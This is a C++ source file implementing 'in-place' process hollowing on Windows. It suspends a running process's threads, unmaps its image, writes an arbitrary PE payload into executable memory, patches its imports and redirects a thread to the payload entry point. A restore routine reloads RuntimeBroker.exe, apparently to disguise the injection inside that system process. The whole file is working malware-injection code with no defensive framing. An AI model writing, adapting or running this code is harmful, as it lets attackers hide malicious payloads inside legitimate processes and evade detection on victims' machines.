#include "hollow_inplace.h"
#include <winternl.h>
#include <tlhelp32.h>
#include <cstring>
#include <string>

typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);

struct PEInfo {
    IMAGE_NT_HEADERS64* nt = nullptr;
    size_t headers_size = 0;
    size_t image_size   = 0;
    uintptr_t entry_rva = 0;
};

static bool parse_pe(std::vector<uint8_t>& buf, PEInfo& out) {
    if (buf.size() < sizeof(IMAGE_DOS_HEADER)) return false;
    auto dos = (IMAGE_DOS_HEADER*)buf.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if ((size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > buf.size())
        return false;
    auto nt = (IMAGE_NT_HEADERS64*)(buf.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    out.nt           = nt;
    out.headers_size = nt->OptionalHeader.SizeOfHeaders;
    out.image_size   = nt->OptionalHeader.SizeOfImage;
    out.entry_rva    = nt->OptionalHeader.AddressOfEntryPoint;
    return true;
}

static std::vector<uint8_t> read_file(const std::wstring& path) {
    std::vector<uint8_t> out;
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return out;
    LARGE_INTEGER sz{};
    GetFileSizeEx(f, &sz);
    out.resize((size_t)sz.QuadPart);
    DWORD got = 0;
    ReadFile(f, out.data(), (DWORD)out.size(), &got, nullptr);
    CloseHandle(f);
    out.resize(got);
    return out;
}

bool freeze_process(DWORD pid, std::vector<SavedThread>& out) {
    out.clear();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;

    THREADENTRY32 te{ sizeof(te) };
    if (!Thread32First(snap, &te)) { CloseHandle(snap); return false; }

    do {
        if (te.th32OwnerProcessID != pid) continue;
        HANDLE th = OpenThread(
            THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT,
            FALSE, te.th32ThreadID);
        if (!th) continue;
        if (SuspendThread(th) == (DWORD)-1) { CloseHandle(th); continue; }
        CONTEXT ctx{};
        ctx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(th, &ctx)) {
            ResumeThread(th); CloseHandle(th); continue;
        }
        out.push_back({ th, te.th32ThreadID, ctx });
    } while (Thread32Next(snap, &te));

    CloseHandle(snap);
    return !out.empty();
}


// ---- import resolver -------------------------------------------------------
// Process hollowing bypasses the Windows loader, so the payload's IAT is
// never filled. Walk the payload's import directory, LoadLibrary/GetProcAddress
// each symbol in our process, and write the real addresses into the remote IAT.
static bool resolve_imports(HANDLE hProc, uintptr_t base, PEInfo& pinfo) {
    auto& imp_dir = pinfo.nt->OptionalHeader
                        .DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (imp_dir.Size == 0) return true;

    uintptr_t desc_addr = base + imp_dir.VirtualAddress;
    IMAGE_IMPORT_DESCRIPTOR desc{};

    for (;;) {
        SIZE_T got = 0;
        if (!ReadProcessMemory(hProc, (LPCVOID)desc_addr,
                               &desc, sizeof(desc), &got)) return false;
        if (desc.Name == 0) break;

        char dll_name[256] = {};
        ReadProcessMemory(hProc, (LPCVOID)(base + desc.Name),
                          dll_name, 255, &got);

        HMODULE hDll = LoadLibraryA(dll_name);
        if (!hDll) { desc_addr += sizeof(desc); continue; }

        uintptr_t thunk      = base + desc.FirstThunk;
        uintptr_t orig_thunk = desc.OriginalFirstThunk
                             ? base + desc.OriginalFirstThunk
                             : thunk;

        for (;;) {
            uint64_t entry = 0;
            ReadProcessMemory(hProc, (LPCVOID)orig_thunk,
                              &entry, sizeof(entry), &got);
            if (entry == 0) break;

            FARPROC fn = nullptr;
            if (entry & 0x8000000000000000ULL) {
                fn = GetProcAddress(hDll,
                     (LPCSTR)(uintptr_t)(entry & 0xFFFF));
            } else {
                char fname[256] = {};
                ReadProcessMemory(hProc, (LPCVOID)(base + entry + 2),
                                  fname, 255, &got);
                fn = GetProcAddress(hDll, fname);
            }

            uint64_t addr = (uint64_t)fn;
            WriteProcessMemory(hProc, (LPVOID)thunk,
                               &addr, sizeof(addr), &got);

            orig_thunk += sizeof(uint64_t);
            thunk      += sizeof(uint64_t);
        }
        desc_addr += sizeof(desc);
    }
    return true;
}

bool hollow_inplace(DWORD pid,
                    const std::vector<uint8_t>& payload,
                    InplaceHollow& out) {
    out.pid = pid;
    std::vector<uint8_t> local(payload);
    PEInfo pinfo{};
    if (!parse_pe(local, pinfo)) return false;

    out.hProc = OpenProcess(
        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE |
        PROCESS_VM_OPERATION | PROCESS_SUSPEND_RESUME, FALSE, pid);
    if (!out.hProc) return false;

    if (!freeze_process(pid, out.threads)) {
        CloseHandle(out.hProc); out.hProc = nullptr; return false;
    }

    PROCESS_BASIC_INFORMATION pbi{};
    auto NtQIP = (decltype(&NtQueryInformationProcess))GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQueryInformationProcess");
    ULONG ret = 0;
    if (!NtQIP || NtQIP(out.hProc, ProcessBasicInformation,
                        &pbi, sizeof(pbi), &ret) < 0) {
        restore_inplace(out); return false;
    }
    uintptr_t img = 0; SIZE_T got = 0;
    ReadProcessMemory(out.hProc,
        (LPCVOID)((uintptr_t)pbi.PebBaseAddress + 0x10),
        &img, sizeof(img), &got);
    if (!img) { restore_inplace(out); return false; }
    out.old_base = img;

    MEMORY_BASIC_INFORMATION mbi{};
    VirtualQueryEx(out.hProc, (LPCVOID)img, &mbi, sizeof(mbi));
    out.old_size = mbi.RegionSize;

    auto NtUnmap = (pNtUnmapViewOfSection)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtUnmapViewOfSection");
    if (!NtUnmap || NtUnmap(out.hProc, (PVOID)img) < 0) {
        restore_inplace(out); return false;
    }

    LPVOID nb = VirtualAllocEx(out.hProc, (LPVOID)img, pinfo.image_size,
                               MEM_COMMIT | MEM_RESERVE,
                               PAGE_EXECUTE_READWRITE);
    if (!nb) nb = VirtualAllocEx(out.hProc, nullptr, pinfo.image_size,
                                 MEM_COMMIT | MEM_RESERVE,
                                 PAGE_EXECUTE_READWRITE);
    if (!nb) { restore_inplace(out); return false; }
    out.new_base = (uintptr_t)nb;
    out.new_size = pinfo.image_size;
    out.payload_entry = out.new_base + pinfo.entry_rva;

    SIZE_T written = 0;
    WriteProcessMemory(out.hProc, nb, local.data(),
                       pinfo.headers_size, &written);

    auto sec = IMAGE_FIRST_SECTION(pinfo.nt);
    for (WORD i = 0; i < pinfo.nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (sec->SizeOfRawData == 0) continue;
        void* dst = (uint8_t*)nb + sec->VirtualAddress;
        void* src = local.data() + sec->PointerToRawData;
        WriteProcessMemory(out.hProc, dst, src,
                           sec->SizeOfRawData, &written);
    }

    if (!resolve_imports(out.hProc, out.new_base, pinfo)) {
        std::puts("[-] import resolve failed");
        restore_inplace(out); return false;
    }
    if (out.threads.empty()) { restore_inplace(out); return false; }

    CONTEXT ctx = out.threads[0].ctx;
    ctx.Rip = out.payload_entry;
    LPVOID new_stack = VirtualAllocEx(out.hProc, nullptr, 0x10000,
                                      MEM_COMMIT | MEM_RESERVE,
                                      PAGE_READWRITE);
    if (new_stack)
        ctx.Rsp = (((uintptr_t)new_stack + 0x10000 - 0x100) & ~0xFull) - 8;

    if (!SetThreadContext(out.threads[0].hThread, &ctx)) {
        restore_inplace(out); return false;
    }
    ResumeThread(out.threads[0].hThread);
    out.ok = true;
    return true;
}

bool restore_inplace(InplaceHollow& ih) {
    if (!ih.hProc) return false;
    auto clean = read_file(L"C:\\Windows\\System32\\RuntimeBroker.exe");
    if (clean.empty()) return false;

    PEInfo pinfo{};
    if (!parse_pe(clean, pinfo)) return false;

    SIZE_T written = 0;
    WriteProcessMemory(ih.hProc, (LPVOID)ih.old_base,
                       clean.data(), pinfo.headers_size, &written);

    auto sec = IMAGE_FIRST_SECTION(pinfo.nt);
    for (WORD i = 0; i < pinfo.nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (sec->SizeOfRawData == 0) continue;
        void* dst = (uint8_t*)ih.old_base + sec->VirtualAddress;
        void* src = clean.data() + sec->PointerToRawData;
        WriteProcessMemory(ih.hProc, dst, src,
                           sec->SizeOfRawData, &written);
    }

    for (auto& st : ih.threads) {
        SetThreadContext(st.hThread, &st.ctx);
        ResumeThread(st.hThread);
    }
    return true;
}

void free_hollow(InplaceHollow& ih) {
    for (auto& st : ih.threads)
        if (st.hThread) CloseHandle(st.hThread);
    ih.threads.clear();
    if (ih.hProc) { CloseHandle(ih.hProc); ih.hProc = nullptr; }
    ih.ok = false;
}
